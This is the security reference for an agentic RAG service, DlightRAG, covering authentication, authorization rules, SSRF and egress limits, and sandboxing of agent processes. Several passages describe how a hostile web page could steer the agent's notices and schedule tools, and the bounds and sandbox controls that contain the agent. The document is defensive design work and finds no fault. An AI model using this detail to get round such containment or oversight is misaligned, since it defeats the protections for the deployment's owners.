# Security

This document owns authentication, identity-provider boundaries, authorization, ingress
responsibility, resource handling and browser Artifact isolation. Field defaults are in
[Configuration](configuration.md), public payloads in [Interfaces](interfaces.md).

DlightRAG verifies credentials and maps claims to workspaces and actions. It issues no
OAuth tokens, manages no users or passwords of its own and provides no identity-provider
login. The passwords it holds are the Agent's, on third-party sites
([Agent Accounts](#agent-accounts)).

Examples are YAML. Each setting is also `DLIGHTRAG_ACCESS__<FIELD>`, which is where a
deployment of the checked-in `config.yaml` keeps it (`.env.example`), so issuer, audience
and people stay out of the repository.

## Authentication Modes

| Mode | Intended use | Owner |
|---|---|---|
| `none` | Loopback development only | The deployment owner |
| `simple` | One owner's deployment behind a bearer token | The deployment owner |
| `jwt` | Externally issued, user-scoped signed tokens | One per issuer and subject |

An owner holds Sessions, Runs, Profile Memory, Personal MCP Connections and Agent
Accounts. `none` and `simple` admit every caller as the same deployment owner, so switching
between them keeps that owner's data. Use `jwt` when several people share a deployment.

A non-loopback REST or MCP listener with `none` is refused unless
`access.allow_insecure_no_auth: true`. CORS stays closed (the Web is same-origin); name
origins in `access.cors_allow_origins` only for a cross-origin browser client.

### Simple Bearer

```yaml
# config.yaml
access:
  auth_mode: simple
```

```bash
# .env or an orchestrator Secret
DLIGHTRAG_ACCESS__API_TOKEN=<generated-by-openssl-rand-base64-32>
```

Clients send `Authorization: Bearer <generated>`. Whoever holds the token is the deployment
owner, with its Profile Memory and Connections, including the external accounts those
authorize: treat it as that owner's password. `X-User-Id` on REST only names the actor in
audit records and never selects an owner. `simple` is admission control, not multi-user
authorization.

### Static JWT

JWT mode requires `sub`, which becomes `user_id`.

```yaml
# config.yaml
access:
  auth_mode: jwt
```

```bash
# .env or an orchestrator Secret
DLIGHTRAG_ACCESS__JWT_VERIFICATION_KEY=<key-or-public-pem>
```

A static key is a shared `HS256` secret unless `jwt_algorithm` names another; name
`RS*` or `ES*` for an issuer public-key PEM. Issuer and audience claims are validated when
configured. DlightRAG never signs, renews or mints tokens.

### Published Keys (OIDC)

Prefer an issuer's published, rotating keys (Entra, Okta, Auth0, Keycloak, Cloudflare
Access, Cognito and similar):

```yaml
access:
  auth_mode: jwt
  jwt_issuer: https://login.example.com/tenant/v2.0
  jwt_audience: api://dlightrag
```

DlightRAG reads the key set from the issuer's OpenID discovery document
(`<issuer>/.well-known/openid-configuration`), which must name this exact issuer, and
verifies each token with the algorithm its key names. Set `jwt_jwks_url` only for an issuer
without discovery and `jwt_algorithm` only to pin one. Published keys verify any token their
issuer signs, so `audience` is required with them: one value or a list, any match passes.

### MCP OAuth Discovery

DlightRAG can advertise its MCP HTTP listener as an OAuth 2.1 resource server; the
external issuer still authenticates users and issues tokens.

```yaml
access:
  auth_mode: jwt
  jwt_issuer: https://auth.example.com
  jwt_audience: api://dlightrag-rest
interfaces:
  mcp:
    transport: streamable-http
    resource_server_url: https://rag.example.com/mcp
```

This publishes RFC 9728 metadata and a `WWW-Authenticate` discovery challenge. The
externally reachable URL cannot be inferred from a bind address. For native MCP OAuth it is
also the exact expected token audience, independent of the REST and Web audience settings.
Omit it when MCP clients already hold directly supplied JWTs.

## Edge-Asserted Web Identity

Web can verify a credential forwarded by an authenticating edge. REST and MCP verify their
own bearer JWTs and never accept edge assertions.

```yaml
access:
  auth_mode: jwt
  jwt_issuer: https://<team>.cloudflareaccess.com
  jwt_audience: <application-aud-tag>
  web_identity:
    edge: cloudflare        # cloudflare | azure | aws
```


The edge only decides where the Web finds the token. The Web verifies it like a REST
bearer, but only against an issuer's published keys, never a static key.
`web_identity.issuer` and `.audience` default to the API's, and `.jwks_url` to the API's key
set while the Web keeps the API's issuer. Set them only when the edge's tokens differ, such
as an Azure ID token whose audience is the App Registration client ID.

| Edge | Verified credential | Its issuer and audience |
|---|---|---|
| Cloudflare Access | `Cf-Access-Jwt-Assertion`, fallback `CF_Authorization` JWT cookie | Team domain + application AUD |
| Azure Easy Auth | `X-MS-TOKEN-AAD-ID-TOKEN` | Entra issuer + App Registration client ID |
| AWS Amplify/CloudFront | Forwarded `Authorization` bearer | IdP issuer + app client ID |

Owner identity is `(iss, sub)`, so changing issuer creates a different owner even for the
same person. Azure's unsigned `X-MS-CLIENT-PRINCIPAL` is never read. Missing or invalid edge
credentials return 401; DlightRAG renders no login page.

The origin must accept traffic only from the configured edge: cryptographic verification
does not make arbitrary header injection safe. State-changing Web routes also require an
exact same-origin `Origin` and a double-submit `dlightrag_web_csrf` cookie echoed as
`X-CSRF-Token`; a refused request gets 403 in the shared error envelope with
`error_kind: "cross_origin_rejected"`. A proxy that does not forward the browser's `Host`
refuses every write this way. With `auth_mode: none` the check covers only
`/web/api/connections/mcp`, `/web/api/agent-accounts`, `/web/api/memory`,
`/web/api/privacy` (Conversation Contribution), `/web/api/push` and `/web/api/video-playback`.

### Entra Example

Use one API App Registration with access-token version 2, an exposed delegated scope and
optionally App Roles assigned to groups.

```yaml
access:
  auth_mode: jwt
  jwt_issuer: https://login.microsoftonline.com/<TENANT_ID>/v2.0
  jwt_audience: <API_CLIENT_ID>
```

Common mistakes:

- v2 tokens use the `/v2.0` issuer and the client-ID GUID audience; v1 differs.
- App Roles give stable strings in `roles`; raw `groups` holds object IDs and can overage
  around 200 groups.
- A client must request the exposed API scope to receive the API audience.

Map App Roles through `access.control.rules`.

### Cloudflare Access Example

Each person signs in to Access with a one-time emailed code, and the Access application
lists exactly the emails that may. Access signs a JWT for that person (`sub` is their stable
Access identity, `email` their address) and forwards it as `Cf-Access-Jwt-Assertion`. The
Web verifies it against the team's keys, so every email is its own owner.

```yaml
access:
  auth_mode: jwt
  jwt_issuer: https://<team>.cloudflareaccess.com
  jwt_audience: <application-aud-tag>
  web_identity:
    edge: cloudflare
```

- Cover `/web` with the application and leave `/static` public; it holds only Web assets.
- Add a Bypass application for `/web/oauth/connections/mcp/client-metadata`: an
  authorization server fetches it without an Access session. Cloudflare's
  [Security Insights](https://developers.cloudflare.com/security/security-insights/)
  reports the bypass as an overprovisioned access policy. The document is public by protocol,
  so archive the insight as accepted risk: restricting it answers that fetch with the Access
  login page.
- REST and MCP clients present the same person's token as a bearer
  (`cloudflared access token -app=https://<host>/web`), which the `jwt_*` settings verify,
  so they act as that person too.

## Unauthenticated Front Doors

These paths answer without a session, each deliberately: `/health` and `/ready` for a load
balancer, `/web/oauth/connections/mcp/client-metadata` for an authorization server with no
cookie, and `/.well-known/security.txt` ([RFC 9116](https://www.rfc-editor.org/rfc/rfc9116))
so a reporter can find a mailbox without an account (it is outside the `/web*` cookie
middleware and exposes no state; [disclosure process](trust/vulnerability-disclosure.md)).
Also unauthenticated, as framework defaults: `/web/login`, `/web/logout`, the `/static`
mount, and FastAPI's `/docs`, `/redoc` and `/openapi.json`, which a deployment exposes or
closes at its ingress.

## Ingress Responsibilities

The application enforces:

- authentication, authorization and owner scope;
- idempotency and changed-input conflict;
- URL redirect, DNS and SSRF checks, and upload and fetch byte, archive, part and pixel
  bounds;
- a streaming receive cap before parsers;
- durable lease fencing;
- client and model output sanitization; and
- provider concurrency and per-call timeouts.

Ingress owns TLS and certificates, DDoS and volumetric protection, WAF signatures, IP, geo
and bot policy, request quotas and rates, and connection caps. That includes the TLS floor:
serve the Web hostname at TLS 1.2 or newer with HSTS, because the application terminates no
TLS and can enforce neither (both are zone settings at the edge, "Minimum TLS Version" and
HSTS in Edge Certificates; a per-hostname minimum needs Advanced Certificate Manager).
DlightRAG ships no in-process WAF or rate limiter, and SIEM systems observe rather than
block inline.

Accepted Retrieval and Answer Runs queue under local worker saturation up to the
deployment-wide Query-lane nonterminal admission limit; Corpus Mutation Runs have their own
limit and per-writer concurrency
([configuration](configuration.md#runruntime-lanes-and-retention);
[load evidence](run-runtime.md#load-evidence)). Monitor PostgreSQL and blob growth and
rate-limit acceptance before either limit. `none` and `simple` collapse callers into one
owner and need an already restricted network boundary.

`GET /health` and `GET /ready` are unauthenticated. Health performs no database, corpus,
parser or model I/O; readiness briefly caches only the writable Operational State verdict.
Both expose only fixed component details, the sandbox runtime (ADR 0122) and the Model
Bindings state with the head's revision (for a failed first-start seed, at most ten places
in fixed words and a count, never a reason, which goes to the log), and never credentials,
endpoint URIs, free text from a seed or corpus, or inherited environment values.

### Per-Surface Front Doors

REST and Web share the API process (default port 8100); MCP has its own listener (8101). A
browser proxy may front only `/web` and `/static`, while REST and MCP clients supply bearer
tokens. Web documents are served only under `/web` and refuse framing
(`frame-ancestors 'none'`); `/static` serves no HTML. A proxy that terminates TLS must be
trusted for `X-Forwarded-Proto` (uvicorn's `FORWARDED_ALLOW_IPS`), or the API sees `http`,
same-origin checks refuse every browser write and the OAuth callback is addressed over
`http`. Compose trusts loopback and private networks. Bearer tokens verify under the `jwt_*`
settings; an edge token whose audience differs sets `web_identity.audience`. Native MCP
OAuth requires the exact public MCP resource URL as audience.

The live preview's frames socket is authenticated by the session cookie (or edge
credential) and an `Origin` exactly the application's own, and is refused before any frame
with `4401` (no credential) or `4403` (missing or foreign `Origin`). It is read-only, so it
needs no CSRF token; the `control` and `input` writes keep the CSRF header and
`Idempotency-Key` ([protocol](interfaces.md#web)).

Driving is a separate credential the stream never carries. Taking the seat mints a 256-bit
token answered only to that request; what every reader of a Run receives holds a display
label (`viewer-3f9a1c04`), so a second reader that replays the broadcast is refused as
`taken_over`. Handing the seat back, idle release and session end spend the token, so the
next seat is different. It is a bearer credential (the write routes conclude from header and
cookie, not connection), never logged and never put in a shared stream.

## Authorization Model

Authentication asks who; authorization asks which product action on which workspace.

```text
verified JWT claims
  -> deployment Access Rules, and the Workspace's creator
  -> canonical Workspace + Action
  -> allow or deny
```

A rule matches claim name and value, workspace pattern and action pattern. Rules and the
creator grant combine with OR; there are no deny rules, and no match means deny.

```yaml
access:
  auth_mode: jwt
  control:
    rules:
      - claim: roles
        value: finance.members
        workspaces: [finance]
        actions: [common_user]
      - claim: roles
        value: legal.readers
        workspaces: [legal]
        # No preset is read-only, so a read-only grant names the read Actions.
        actions:
          - workspace.query
          - workspace.list_files
          - workspace.download_source
          - workspace.read_metadata
          - workspace.read_visual_asset
```

Rules require JWT auth, and any rule puts every action under rules. Without rules every
authenticated caller holds every action, as in local development. Claim values may be
strings or list members. Workspace patterns are a canonical ID or `*`. Action patterns are
exact, `*`, a prefix such as `workspace.*`, or a preset. A pattern that names no preset and
no Action is refused at start.

### Workspace Creators

Each workspace records the owner that created it. Once rules apply, the creator holds the
`common_user` actions, `workspace.reset` and `workspace.delete` on it beyond what rules
grant, so people see and change what they create and others only where rules grant.
`workspace.storage_status` and deployment-wide actions stay with rules. A workspace the
deployment registers itself, such as the default, has no creator. Workspace ids are
deployment-wide: creating a name someone else holds is refused as existing.

One administrator, a default everyone contributes to, and workspaces of their own for
everyone else:

```yaml
access:
  control:
    rules:
      - {claim: email, value: admin@example.com, workspaces: ["*"], actions: [admin]}
      - {claim: iss, value: "https://<team>.cloudflareaccess.com", workspaces: [default], actions: [common_user]}
      - {claim: iss, value: "https://<team>.cloudflareaccess.com", workspaces: ["*"], actions: [workspace.create]}
```

A Corpus Mutation Run shows to whoever submitted it. Others reach it through its workspace,
and a workspace its creator holds shows them only the Runs that creator submitted, so a
deleted workspace's history never passes to whoever creates the same name next. Seeing a Run
never lets anyone cancel or resume it: that needs the Run's action on its workspace now. The
Web offers on each workspace only the changes its caller may make
([ADR 0008](adr/0008-lightrag-owned-corpus-storage-composition.md)).

### Actions And Presets

| Action | Meaning |
|---|---|
| `workspace.query` | Retrieve/answer |
| `workspace.ingest` | Start ingestion/replacement/retry, including repair resume for those actions |
| `workspace.list_files` | List files |
| `workspace.delete_files` | Delete files, including repair resume for deletion |
| `workspace.download_source` | Download retained source |
| `workspace.read_metadata` | Read metadata |
| `workspace.update_metadata` | Update metadata |
| `workspace.read_visual_asset` | Read rendered visuals |
| `workspace.create`, `.reset` | Workspace creation and identity-preserving Corpus Reset, including repair resume/supersession for reset |
| `workspace.delete` | Workspace Delete, including repair resume for it; unknown mutation actions fail closed to this action |
| `workspace.storage_status` | Read storage/promotion state |
| `models.manage` | Manage the deployment's models: its [Model Connections](#model-connections) and keys, and the model catalogue |
| `runtime_policy.manage` | Read and change the deployment's Runtime Policies |
| `deployment_notices.read` | Read the deployment's [Notices](domain-language.md#notices): the models not being available, an operator's note |
| `protected_skill_text.read` | Be shown a protected Skill's own text on the reader surfaces (the transcript, the Inspector, a run's events and answer) instead of `[...]` ([ADR 0046](adr/0046-a-skills-documents-are-its-authors-to-publish.md)): the administrator's view, since the administrator can read the Skill's files on the server |

| Preset | Expansion |
|---|---|
| `common_user` | query, list/download files, read metadata/visual assets, ingest, update metadata, delete files |
| `admin` | every action |

Presets affect only Actions, never Workspace matching. Deployment-wide actions require
`workspaces: ["*"]`.

`common_user` holds none of `models.manage`, `runtime_policy.manage`,
`deployment_notices.read` and `protected_skill_text.read`; `admin` over every workspace, or a
rule that names the action over every workspace, does. A Runtime Policy lists the people it
targets, so even reading one needs the action. A caller's own Notices (their Schedules,
goals and Connections) need no Action; a caller without `deployment_notices.read` sees no
deployment Notice, not even that there are any.

With no access rules every authenticated caller holds every Action, so a `jwt` deployment
with several people shows deployment Notices and protected Skills' text (built-ins and the
operator's own, masked as `[...]` for ordinary readers) to everyone. A deployment that wants
them held back writes rules under which non-administrators hold no rule granting the
action. A rule with action pattern `*` (the `admin` preset) grants
`protected_skill_text.read`, so give a group that should be masked its actions by name or
`common_user`.

Actions guard the corpus and the deployment's settings, not what a person does with their
own state: rating their own answer, their history, Memory, Connections and steering are kept
under their owner id and need no workspace access (whether feedback is offered is a
[Runtime Policy](interfaces.md#runtime-policies)). Their Conversation Contribution
([ADR 0010](adr/0010-separate-run-blob-plane-from-operational-state.md)), whether their
conversations may be used to evaluate and train models, is theirs too: on by default until
turned off, with no action guarding it. In `none` and `simple` every caller is one owner, so
one switch covers REST and MCP clients as well.

### Source Of Truth And Revocation

The IdP owns users and claims; deployment configuration owns claim-to-workspace rules.
DlightRAG stores no users, custom roles, invitations or membership ACLs. It records each
workspace's creator and the [Runtime Policies](interfaces.md#runtime-policies), whose rules
name people by claims to decide what they are offered and how much they may use (effort,
Answers in progress), never which workspaces they reach. PostgreSQL is trusted application
storage without row-level security: this is not database-enforced tenant isolation.

Explicit workspace requests are checked before acceptance; `all_workspaces` expands only to
currently authorized query workspaces; source and visual routes recheck the actual
workspace. An accepted Retrieval or Answer Run pins its Workspace set, not claims, so a
later rule or IdP change does not revoke that Run; follow-up and fork recheck.

A Run nobody submits (a queued message, a goal's next round, a woken turn) is still
checked. Every acceptance of an Answer asks the access rules for the workspaces it takes
(a test fails an entry that passes `policies=` without the check), using the owner and what
the continued Run kept of its person (`policies.standing`: only the claims the rules name,
with `confirmed_at`). It takes the workspaces it was started in that the person may still
read, and none left means it is not started. So a withdrawn rule, or a workspace re-created
by a new owner, reaches the next automatic Run without a person's turn.

A claim withdrawn at the IdP shows only in the person's next token, so a kept identity is
trusted for `standing.max_age_days` (Runtime Policy `standing`, default 30), counted from
when the person last confirmed it: their turn in the conversation or, for a Schedule, their
last create, edit or resume (for one the Agent or the deployment made on the latest turn's
identity, when that turn presented it). Past it a Run nobody submits is not started (a
Schedule's Fire is skipped with the reason noted and the owner told once, nothing paused); a
person's message renews it, and a chain of automatic Runs never does. Lowering the age
applies at once to identities already recorded (`PUT /web/api/runtime-policies/standing`
takes no rule that tells people apart). To end trust sooner, lower it, shorten the token
lifetime and, for someone who is away, withdraw the rule.

A deployment with no access rules keeps nothing that ages: chains carry their policy values
without an age cap, and every signed-in user holds `runtime_policy.manage` (Settings says so
above the policies). A deployment that wants them held back writes rules. A refused goal
round blocks its goal with the reason; queued words stay queued and a wake stays unanswered,
and the owner is told once (`conversation.turn_refused`). A deployment that had no rules and
writes some starts nothing automatic in an old conversation until a person's turn there.

Withdrawal stops what is new. The owner keeps their conversation record: the history page,
`read_conversation` and `copy_from_conversation` read it under the owner, not the searched
workspaces. After withdrawal a new retrieval, a source download and a visual asset are
refused, checked at the moment asked.

Corpus Mutation status and events recheck that the caller may see the Run (through its
Workspace or as submitter); cancellation and repair resume also recheck the Run's action on
that Workspace; all fail closed. REST and MCP status projections recheck current
source-download and visual-asset actions, and canonical results never persist
authorization-dependent URLs. Trusted Application callers supply their own Retrieval
projection. JWT changes are seen when a new token arrives, so use short lifetimes where
revocation latency matters.

For user-managed, deny, hierarchy or resource-level policy use a policy store; where
regulation requires database-enforced tenant separation use separate deployments or
databases, or PostgreSQL RLS.

## Source Download Boundary

Public source payloads carry a stable `source_uri` and, on HTTP, a projected `download_url`
with only document ID and workspace, never local paths or stored locators. REST and Web
download routes recheck `workspace.download_source` before streaming retained bytes or
redirecting to Azure, S3 or queryless HTTPS, and require
`_dlightrag_finalization_complete=true`: guessed IDs of pending, failed, legacy-unproven
or LightRAG-bypass documents return 404. Full and thumbnail image routes enforce the same,
including on cache hits, and answer `Cache-Control: private, no-store`.

Signed or query-bearing URLs are fetch credentials, not durable locators: retain the bytes
or give a separate queryless `download_uri`; signed queries never become provenance or
source-contract logs. Corpus Mutation Runs keep the accepted fetch input, handoff checkpoint
and operator repair confirmation until the seven-day terminal retention floor, so treat
Operational State as secret storage and restrict its access.

## Answer Resources And Execution

Attachments are bounded by count, bytes per item and in total, archive expansion and decoded
pixels before orchestration. Links and `read_resource(url=...)` targets admit only anonymous
HTTP(S), without embedded or signed-query credentials, fragments, localhost or private
destinations or unsafe redirects. The shared egress boundary repeats the scheme, host, DNS
and SSRF checks at every redirect, pins the validated address per connection and never
downgrades HTTPS to HTTP. Agent reads can vary only `User-Agent`, `Accept` and
`Accept-Language`; cookies, authorization, other headers and browser sessions are
unavailable. Without its own `User-Agent` a read names the product and version; the
operator's declared User-Agent goes only to the domains a Module registers it for, judged
hop by hop. The Agent's only sessions are the Run-scoped Agent Browser's: anonymous contexts
that may sign in with the Agent's own accounts, never the owner's
([boundary](#agent-browser-boundary), [accounts](#agent-accounts)). A successful acquisition
becomes one immutable run snapshot.

MarkItDown runs without plugins or network, and OOXML files pass central-directory zip-bomb
checks first. Full bytes never enter model context: only bounded text windows and search
results, safe observations and budgeted images. Reading from a line and searching pass the
same admission, egress and quota checks as reading from the start. Only Evidence ledger
entries are citable (not Profile Memory, Skill metadata or incidental child summaries).
Public Child Session observation gives attributable status, a bounded transcript, queued and
consumed controls, questions and Evidence handles, and strips `host_state`, plan, budget,
context snapshots, fencing and provider-private reasoning. The owner's Web trace does carry
each assistant message's reasoning (bounded to 4000 characters, through the reader content
gate, live `reasoning` stream included); the Run panel states none
([ADR 0039](adr/0039-observability-is-always-on-and-the-seam-masks-private-data.md),
[ADR 0002](adr/0002-browser-wire-validation.md)).

Skill text is untrusted reference context: loading `council` or any Skill cannot widen child
tools. A child inherits its parent's tools except the Run's authority (roster controls, the
goal, durable owner memory writes, the user's Schedules, publication) and never holds
`send_to_conversation`, `flag_for_owner` or a Fire's `update_schedule`. A parent may narrow
the list; a name the Run does not offer is left out, not an error
([ADR 0019](adr/0019-turn-accurate-forking-and-the-carry-point.md)). User-cancelled child
work cannot resume without an explicit authorized override, whole-Run cancellation cascades
to children, and a browser or SSE disconnect only detaches the observer. Admitted bytes are
content-addressed within one owner, stored only after validation and linked atomically before
their effect settles; deduplication never crosses owners.

Only a settled parent-Session `attach_artifact` call authorizes an Agentspace root for
publication: Child Sessions lack the capability, and answer or Markdown `artifact:` links
grant none. At the terminal boundary the Host rechecks the raw digest and size, validates the
safe dependency closure and fails closed for missing, stale or unattached roots. Published
descriptors and bytes stay owner and run scoped
([ADR 0016](adr/0016-one-run-resource-read-surface.md)).

Execution modes:

- `disabled`: no local execution tools;
- `sandbox`: rooted file tools in the application, and every Agent process (`bash`, Skill
  scripts, the search tools' `rg` and `fd`) in a sandbox container of the Run's own, created
  by an OpenSandbox server at the Run's first process and killed when it settles
  ([ADR 0122](adr/0122-the-agents-processes-run-in-an-opensandbox-sandbox-and-the-kernel-stays-ours.md)).
  A Child shares its parent's sandbox and Agentspace; no two Runs share one. No mode runs an
  Agent process beside the application.

A sandbox sees a mount list that code declares, not a path list a deployment edits:

| Mount | Access |
|---|---|
| The Run's Agentspace epoch, at the path the application uses | read-write; the working directory |

The corpus tree, configuration, project tree, other Runs' Agentspaces and the application's
environment are not in a sandbox, and a declared layer that overlaps the corpus or project
tree fails composition. The sandbox is built from the application's own image, which carries
no configuration and no secret; its environment is the image's plus a fixed set (a `HOME`
and temporary directory in the Agentspace, locale and time zone), so nothing needs
scrubbing. It runs as the image's unprivileged user, the application's own, so the
application can read what an Agent writes.
[`materialize`](resource-reading.md#materialize) copies a Resource's admitted bytes, or the
text a read of it sees, through the application, so the shell gains no credential and no
route to the Blob plane. It acquires a `url` or unread link under `read_resource`'s
public-host policy, and the copy is untrusted content. Its line numbers match
`read_resource`'s, but it is never Evidence: cite a line by reading it through
`read_resource`.

The network is enforced outside the processes, by an egress sidecar the sandbox service
starts beside each sandbox (`dns+nft` mode, IP ranges as well as names). The non-public
ranges (this network, RFC 1918, link-local including cloud metadata, loopback, CGNAT,
documentation, benchmarking, multicast, reserved, IPv6 unique-local and link-local) are
denied in every policy, a constant in code listed ahead of every allow, so a name that
resolves to one is refused whatever the allow-list says. Every sandbox is created with a
policy; without one it would reach the Docker host's published ports, containers on its
networks and other sandboxes' `execd`. The rest depends on the Run's `sandbox_egress`
[Runtime Policy](interfaces.md#runtime-policies), read at acceptance and pinned into the Run
(an unreadable pin is the narrower profile). A Run nobody submits is accepted under the
narrower of the continued Run's and the triggering person's or Run's profile:

- `open` (default): the public network is allowed;
- `allowlist`: everything is denied except `answer.agent.sandbox.egress_allow`.

`execd`, the daemon the application runs commands through, is published on one address of the
Docker host (`publish_host`, never all interfaces) and answers only to a random token
generated for that sandbox, so another sandbox, local process or LAN peer cannot drive it.
That address is loopback on Docker Desktop. On Linux, loopback is unreachable through
`host-gateway`, so `OPENSANDBOX_PUBLISH_HOST` is the docker0 gateway: `execd` ports are then
reachable from that host's containers and guarded by the token alone, while a sandbox is
denied `172.16.0.0/12` by the egress floor. On Kubernetes the server signs tokens from its
own key ring (`[execd] auth_signing_key_file`), the application sends none, and a
NetworkPolicy opens `execd` at the pod address to the application and sandbox service only.
The service's API is protected by `DLIGHTRAG_ANSWER__AGENT__SANDBOX__API_KEY`, kept in
`.env`. A sandbox's CPU, memory and process count are limited, Linux capabilities dropped and
privilege escalation refused; its TTL, renewed while a process runs or is called, ends a
sandbox whose worker died, and a sweep kills sandboxes of Runs without a live lease at their
epoch. The Agentspace quota stays the application's check.

Inside, `execd` puts a floor under every Agent process from the image's `isolation.toml`
(`docker/opensandbox-isolation.toml`): `no_new_privs` and a seccomp deny-list, over processes
that already run unprivileged with no effective capability. The capability layer, which trims
the bounding set, needs `CAP_SETPCAP` that `execd` (also `app`) lacks, so it reports
`degraded` and seccomp holds. Each process logs the layers once, from the first sandbox whose
state it can read: info when it is what the image asks for (that capability state, Landlock
off), a warning when init or seccomp is inactive, the capability layer is neither active nor
`degraded` for that reason, or no state is reported. Landlock, a filesystem allow-list, is
written in that file and off: the 1.3.0 launcher writes diagnostics to every command's
stderr, and the file's paths are the Compose deployment's, so a native application would
find its Agentspace unwritable. The mount list is what confines the filesystem.

An unreachable sandbox service defers the Run as an `agent_sandbox` outage
([RunRuntime](run-runtime.md#lifecycle), ten deferrals) and then fails it
`dependency_unavailable`; no path runs the process on the host. A process call that breaks
in transit fails that call and is never retried. A service that refuses a deployment's
request (a volume or path it cannot mount) is a configuration error: the Agent is told only
that the environment could not start, and the cause is logged.

The boundary depends on the service's runtime, which `/health` and the Run trace report
(`opensandbox:docker`, `opensandbox:kubernetes`, with `+kata`) and DlightRAG does not set:

- On Docker a sandbox is a container sharing the host kernel, held by namespaces, dropped
  capabilities, seccomp and limits; a kernel or runtime escape reaches the host. The service
  holds the Docker socket, which makes it root on that host (the authority a Compose user
  already gives Docker), hence its API key and loopback port.
- On Kubernetes with Kata each sandbox has its own kernel, a second boundary. Owners are
  separated by a sandbox per Run, the mount list and that runtime, not by the service's
  tenants, which are unused. gVisor is refused together with a network policy, and every
  sandbox has one. That deployment also runs `allowlist` and adds an operator overlay to the
  egress image (cluster ranges and a TCP port cap) that no Run policy can reopen
  ([SaaS Deployment](operations.md#saas-deployment)).

The image's `echarts-render` and `html-report`
([Operations](operations.md#agent-chart-rendering)) run inside the same sandbox and reach
nothing new. Their HTML is an Artifact like any other, inert until the reader activates it
under the [browser boundary](#answer-artifact-browser-boundary); `html-report`'s build
refusals spare the author a blank chart and are not a boundary.

The file tools' root checks do not confine a process; its sandbox does. Outside tools are
reached only through the owner's Personal MCP Connections, pinned per Run and gated per
effect, in-flight writes cancelled best-effort and never replayed
([contract](personal-mcp-connections.md)), and through the deployment's
[Agent Browser](#agent-browser-boundary). Network policy can deny access but cannot grant
external account authority. Public Web Search exists only for configured Exa, Tavily or
DeepSeek chains, and Extract for those and the deployment's Agent Browser; provider failures
may fail over, successful empty results do not. All Agent and child mutations are fenced by
owner, run lease, epoch and register sequence, and a completed child outcome is persisted so
replay cannot re-enter it.

### The Owner's Other Conversations

One owner's conversations are isolated by default and readable from each other. A Run with a
workspace (Children included) holds `read_conversation` and `copy_from_conversation`, which
list the owner's other conversations, read one's record and what its owner sees or it holds
(published files, cited sources, Session notes, goal and Schedule) and copy a file or
directory of that tree, saved workspace and turn steps included, into the Run's own
workspace ([ADR 0019](adr/0019-turn-accurate-forking-and-the-carry-point.md)). The boundary:
the Agent reads of another conversation what its owner is shown on opening it, read-only,
and nothing of another owner is readable.

- The owner is the Run's own (`RunFacts.owner_id`); no argument names an owner or Session.
  Another owner's, a nonexistent, deleted or empty conversation and a malformed identifier
  are one answer.
- A saved file is named by its snapshot's manifest, read only if its bytes match the size and
  digest, by a path built from canonical ids and walked without following a link. The content
  store, staging directories and Skills copy are unreachable; `skills/`, `notes/` and `tmp/`
  are left out of listings.
- Record, sources, goal, Schedule and notes are shown as to a reader without any protected
  Skill's text ([ADR 0046](adr/0046-a-skills-documents-are-its-authors-to-publish.md)), even
  for an administrator owner, because what a Run reads becomes part of its own record. A
  published file is the bytes the owner downloads. Turn steps are the Inspector's activity
  page as text, through the same projection, so Tool-call arguments are not in them, and ADR
  0046's limit (a call's subject is the command cut at 64 characters) applies.
- Nothing is written to the conversation read, and a deletion or reset takes it out of reach
  at the next call. A copy is an ordinary file of the Run's conversation, with its lifetime.

`send_to_conversation` writes only between two conversations of one owner. The statement that
keeps the message checks that the target is another of the owner's and begun in a way that
reads messages, and text that reproduces a protected Skill's text is refused. A message may
carry words from an untrusted page, so the reading Run takes it, and the sender's title,
through the protected-text view, in a block marked as data, quoted line by line, bounded in
count and characters (the rest waits for the next Run), never as the owner's instruction.
A woken turn has the harness's fixed words as its question. The sender chooses to ask for a
wake; the harness grants it within a chain limit and hourly limits for the owner and the
woken conversation (Runtime Policy `conversation_messages`). A Child never has the tool. No
file goes with a message.

A wake, a queued message and a goal's next round are nobody's submission, so each is
accepted under the Runtime Policy values (effort ceiling, Answers working, sandbox egress)
of the target conversation's newest Run, never the sender's and never defaults a rule can
only tighten ([ADR 0042](adr/0042-runtime-policies-are-read-at-the-door-and-pinned-into-the-run.md)).
A rule tightened later reaches the next person's turn, not Runs continuing one already
accepted. A conversation that cannot be reached gets one refusal for every cause that would
tell something, from all three tools (the Run's own conversation is named as such only by
`send_to_conversation`); a malformed identifier is refused by the argument check before any
lookup, and a bad path (`..`, a leading `/`, NUL) by words that do not depend on the
conversation.

A request can ask for a Run that holds none of the three tools and reads no message
(`independent`, pinned at acceptance; Profile Memory is not behind it). Only a request that
asks is independent: **a Run submitted over REST or MCP is not independent by default, so
the holder of an owner's token can, through the Agent, read what the owner's Web
conversations hold** (the token is the owner). A caller that does not want that passes
`independent`. An independent conversation is still readable by the owner's others; only a
message to it, and its wake, is refused.

### Agent Schedules

In a turn a person started, the Agent can make, change, pause and delete the user's
Schedules ([ADR 0007](adr/0007-unified-durable-runs-and-execution-lanes.md)). Because a
Schedule runs with nobody watching, the tools are bounded: a scheduled fire, goal round or
any continuation not named a person's never holds them, nor does a Child; the Agent acts
under the identity of the owner's latest human turn (kept one day) and names no owner; the
minimum interval, active-Schedule cap and default token ceiling
(`schedules.min_interval_minutes`, `.max_active_per_owner`,
`.default_max_tokens_per_day`) apply, and it sets no goal and no ceiling of its own. A turn
makes one Schedule, and each records whether the owner, Agent or deployment last wrote it
(`changed_by`). A Schedule may be independent of the owner's other conversations, fixed at
creation (always so if made by an independent Run), and the Agent's tool cannot change it.

A Run a Fire started holds `flag_for_owner` and `update_schedule`. `flag_for_owner` takes one
line, which a page can have steered, so it is bounded
([ADR 0042](adr/0042-runtime-policies-are-read-at-the-door-and-pinned-into-the-run.md) §4):
plain text, one line, at most 200 characters, with line breaks, control characters,
bidirectional overrides and protected Skill lines refused at the tool and again at the
Notice; rendered as characters (never Markdown, HTML or a link) inside the server's words
("The run says: “…”") under the Schedule's name; pointing only at the Run's conversation;
one open Notice per Schedule.

The Fire's `update_schedule` reaches only the Schedule that started it and widens nothing: no
prompt, workspaces, goal or spend ceiling, no clock change for a goal Schedule (only pause
or end), recurrence never closer than `schedules.min_interval_minutes`
(`min_check_interval_minutes` with a check command), a next look at least
`min_interval_minutes` ahead and at most 400 days, pause and end only stopping work, and no
identity renewal. It may set or remove the check command, and a Schedule with one takes no
later next look (`when.at` is refused). So a hostile page can make a watch look later, stop
or end, never more often than the minimum or beyond what the owner set, and every change
shows in the Schedules dialog with the run's line as reason.

A check command is Agent-written code the harness runs at each slot with no model call and
nobody watching ([ADR 0007](adr/0007-unified-durable-runs-and-execution-lanes.md) §3):

| Bound | What holds it |
|---|---|
